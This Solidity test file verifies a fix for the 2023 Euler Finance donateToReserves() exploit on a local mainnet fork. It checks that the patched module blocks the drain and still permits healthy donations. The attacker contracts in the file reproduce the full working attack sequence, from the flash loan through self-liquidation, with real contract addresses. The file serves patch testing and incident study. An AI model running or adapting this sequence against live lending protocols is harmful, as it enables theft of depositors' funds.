// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Euler Finance (March 2023) donateToReserves() exploit.
//
// The fix (patch/fix.diff): EToken.donateToReserves() ends with checkLiquidity(account),
// the same account health check withdraw(), mint(), burn() and transferFrom() already run.
// The patched runtime in patch/runtime/<address>.hex is the patched EToken module source
// (patch/src/contracts/modules/EToken.sol) compiled with the on-chain contract's exact
// compiler settings, immutables (moduleId, moduleGitCommit) carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. The eDAI proxy reaches it through Euler's module dispatcher
// (delegatecall), so etching the module implementation address patches every eToken.
//
// Run: _shared/run_poc.sh 2023-03-Euler_exp --match-path test/Euler_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IETokenLike {
    function deposit(uint256 subAccountId, uint256 amount) external;
    function mint(uint256 subAccountId, uint256 amount) external;
    function donateToReserves(uint256 subAccountId, uint256 amount) external;
    function withdraw(uint256 subAccountId, uint256 amount) external;
    function balanceOf(address account) external view returns (uint256);
    function reserveBalance() external view returns (uint256);
}

interface IDTokenLike {
    function repay(uint256 subAccountId, uint256 amount) external;
    function balanceOf(address account) external view returns (uint256);
}

interface IEulerLiq {
    struct LiquidationOpportunity {
        uint256 repay;
        uint256 yield;
        uint256 healthScore;
        uint256 baseDiscount;
        uint256 discount;
        uint256 conversionRate;
    }

    function liquidate(address violator, address underlying, address collateral, uint256 repay, uint256 minYield)
        external;
    function checkLiquidation(address liquidator, address violator, address underlying, address collateral)
        external
        returns (LiquidationOpportunity memory liqOpp);
}

interface IAaveV2Pool {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

IERC20Like constant DAI = IERC20Like(0x6B175474E89094C44Da98b954EedeAC495271d0F);
IETokenLike constant EDAI = IETokenLike(0xe025E3ca2bE02316033184551D4d3Aa22024D9DC);
IDTokenLike constant DDAI = IDTokenLike(0x6085Bc95F506c326DCBCD7A6dd6c79FBc18d4686);
IEulerLiq constant EULER = IEulerLiq(0xf43ce1d09050BAfd6980dD43Cde2aB9F18C85b34);
IAaveV2Pool constant AAVE_V2 = IAaveV2Pool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);
address constant EULER_PROTOCOL = 0x27182842E098f60e3D576794A5bFFb0777E025d3;

/// The DeFiHackLabs attack from test/Euler_exp.sol (ContractTest.testExploit +
/// executeOperation, Iviolator, Iliquidator), moved into its own contracts so it can run
/// against both versions. Same amounts, same call sequence.
contract EulerAttacker {
    function run() external {
        address[] memory assets = new address[](1);
        assets[0] = address(DAI);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 30_000_000 * 1e18;
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0;
        AAVE_V2.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function executeOperation(address[] calldata, uint256[] calldata, uint256[] calldata, address, bytes calldata)
        external
        returns (bool)
    {
        DAI.approve(address(AAVE_V2), type(uint256).max);
        EulerViolator violator = new EulerViolator();
        EulerLiquidator liquidator = new EulerLiquidator();
        DAI.transfer(address(violator), DAI.balanceOf(address(this)));
        violator.violator();
        liquidator.liquidate(address(liquidator), address(violator));
        return true;
    }
}

contract EulerViolator {
    function violator() external {
        DAI.approve(EULER_PROTOCOL, type(uint256).max);
        EDAI.deposit(0, 20_000_000 * 1e18);
        EDAI.mint(0, 200_000_000 * 1e18);
        DDAI.repay(0, 10_000_000 * 1e18);
        EDAI.mint(0, 200_000_000 * 1e18);
        EDAI.donateToReserves(0, 100_000_000 * 1e18);
    }
}

contract EulerLiquidator {
    function liquidate(address liquidator, address violator) external {
        IEulerLiq.LiquidationOpportunity memory opp =
            EULER.checkLiquidation(liquidator, violator, address(DAI), address(DAI));
        EULER.liquidate(violator, address(DAI), address(DAI), opp.repay, opp.yield);
        EDAI.withdraw(0, DAI.balanceOf(EULER_PROTOCOL));
        DAI.transfer(msg.sender, DAI.balanceOf(address(this)));
    }
}

contract EulerPatchTest is Test {
    // EToken module implementation (eDAI's donateToReserves() runs here via delegatecall).
    address constant ETOKEN_MODULE = 0xbb0D4bb654a21054aF95456a3B29c63e8D1F4c0a;
    string constant PATCHED_RUNTIME = "patch/runtime/0xbb0d4bb654a21054af95456a3b29c63e8d1f4c0a.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_817_995);
        vm.label(address(DAI), "DAI");
        vm.label(address(EDAI), "eDAI");
        vm.label(address(DDAI), "dDAI");
        vm.label(address(EULER), "Euler");
        vm.label(EULER_PROTOCOL, "EulerProtocol");
        vm.label(ETOKEN_MODULE, "ETokenModule");
        vm.label(address(AAVE_V2), "AaveV2");
    }

    function _applyPatch() internal {
        vm.etch(ETOKEN_MODULE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// anvil_state.json already holds code at this test contract's CREATE addresses (the
    /// original run's helper contracts), so the attacker is deployed with CREATE2.
    function _deployAttacker() internal returns (EulerAttacker) {
        return new EulerAttacker{salt: bytes32(uint256(0xe1e7))}();
    }

    /// Control: the unpatched module lets the attacker drain Euler's DAI (same attack, same block).
    function test_vulnerable_exploitDrainsDaiReserves() public {
        uint256 eulerBefore = DAI.balanceOf(EULER_PROTOCOL);
        EulerAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 profit = DAI.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: Euler DAI before", eulerBefore, 18);
        emit log_named_decimal_uint("vulnerable: Euler DAI after", DAI.balanceOf(EULER_PROTOCOL), 18);
        emit log_named_decimal_uint("vulnerable: attacker DAI profit", profit, 18);
        assertGt(profit, 8_000_000 * 1e18, "vulnerable Euler should be drained");
        assertLt(DAI.balanceOf(EULER_PROTOCOL), 1e18, "Euler's DAI is gone");
    }

    /// The patched module: the donation that makes the violator insolvent reverts, the whole
    /// attack unwinds and Euler keeps its DAI.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 eulerBefore = DAI.balanceOf(EULER_PROTOCOL);
        uint256 reserveBefore = EDAI.reserveBalance();
        EulerAttacker attacker = _deployAttacker();

        vm.expectRevert(bytes("e/collateral-violation"));
        attacker.run();

        emit log_named_decimal_uint("patched: Euler DAI before", eulerBefore, 18);
        emit log_named_decimal_uint("patched: Euler DAI after", DAI.balanceOf(EULER_PROTOCOL), 18);
        emit log_named_decimal_uint("patched: attacker DAI", DAI.balanceOf(address(attacker)), 18);
        assertEq(DAI.balanceOf(EULER_PROTOCOL), eulerBefore, "Euler keeps all its DAI");
        assertEq(EDAI.reserveBalance(), reserveBefore, "reserves unchanged");
        assertEq(DAI.balanceOf(address(attacker)), 0, "attacker gets nothing");
    }

    /// The patch keeps donations working: a leveraged account can donate as long as it stays
    /// healthy, a debt-free account can donate its whole balance, and an over-donation reverts.
    function test_patched_healthyDonationsStillWork() public {
        _applyPatch();

        // A leveraged depositor: 1M DAI deposited, 2M minted (eDAI + dDAI).
        address alice = makeAddr("alice");
        deal(address(DAI), alice, 1_000_000 * 1e18);
        vm.startPrank(alice);
        DAI.approve(EULER_PROTOCOL, type(uint256).max);
        EDAI.deposit(0, 1_000_000 * 1e18);
        EDAI.mint(0, 2_000_000 * 1e18);

        uint256 aliceEBefore = EDAI.balanceOf(alice);
        uint256 reserveBefore = EDAI.reserveBalance();
        uint256 donation = 1_000 * 1e18;
        EDAI.donateToReserves(0, donation);
        assertEq(EDAI.balanceOf(alice), aliceEBefore - donation, "alice's eDAI burned");
        assertEq(EDAI.reserveBalance(), reserveBefore + donation, "reserves credited");

        // Donating most of her collateral would leave her debt uncovered: refused.
        vm.expectRevert(bytes("e/collateral-violation"));
        EDAI.donateToReserves(0, 1_000_000 * 1e18);
        vm.stopPrank();

        // A depositor with no debt can still donate everything.
        address bob = makeAddr("bob");
        deal(address(DAI), bob, 50_000 * 1e18);
        vm.startPrank(bob);
        DAI.approve(EULER_PROTOCOL, type(uint256).max);
        EDAI.deposit(0, 50_000 * 1e18);
        uint256 bobE = EDAI.balanceOf(bob);
        uint256 reserveMid = EDAI.reserveBalance();
        EDAI.donateToReserves(0, type(uint256).max);
        vm.stopPrank();
        assertEq(EDAI.balanceOf(bob), 0, "bob donated his whole balance");
        assertEq(EDAI.reserveBalance(), reserveMid + bobE, "reserves credited with bob's eDAI");
        emit log_named_decimal_uint("patched: bob donated eDAI", bobE, 18);
    }
}
